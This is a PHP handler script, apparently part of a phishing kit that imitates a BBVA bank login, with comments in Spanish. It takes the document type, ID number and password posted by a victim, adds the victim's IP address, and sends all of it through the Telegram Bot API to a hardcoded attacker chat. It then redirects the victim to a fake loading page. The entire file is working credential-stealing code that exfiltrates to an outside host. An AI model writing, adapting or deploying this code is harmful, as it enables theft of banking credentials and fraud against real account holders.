<?php
session_start();

if ($_SERVER['REQUEST_METHOD'] === 'POST') {

    // Sanitizar datos del formulario usando htmlspecialchars()
    $tipoDoc = htmlspecialchars($_POST['tipodoc'], ENT_QUOTES, 'UTF-8');
    $usr = htmlspecialchars($_POST['numdoc'], ENT_QUOTES, 'UTF-8');
    $psw = htmlspecialchars($_POST['clvs'], ENT_QUOTES, 'UTF-8');

    // Almacenar el nombre de usuario en la sesión
    $_SESSION['username'] = $usr;

    // Mensaje a enviar
    $ip = $_SERVER['REMOTE_ADDR'];
    $botToken = '8179245771:AAHOAJU9Ncl9oRX4sffF7wguaf5JergGzhU';
    $chatId = '7872284021';
    $text = "BBVA | @BRKNSHINEXXX\n----\n$tipoDoc: $usr\nP4SWD: $psw\nIP: $ip";
    $url = "https://api.telegram.org/bot$botToken/sendMessage?chat_id=$chatId&text=" . urlencode($text);

    // Enviar la solicitud HTTP GET a la API de Telegram usando cURL
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);

    // Comprobar si el mensaje fue enviado exitosamente
    if ($response) {
        header("Location: ../cargando.html");
        exit; // Asegúrate de llamar a exit después de redirigir
    } else {
        echo "Error al enviar el mensaje.";
    }
} else {
    die('Método de solicitud no permitido.');
}
?>
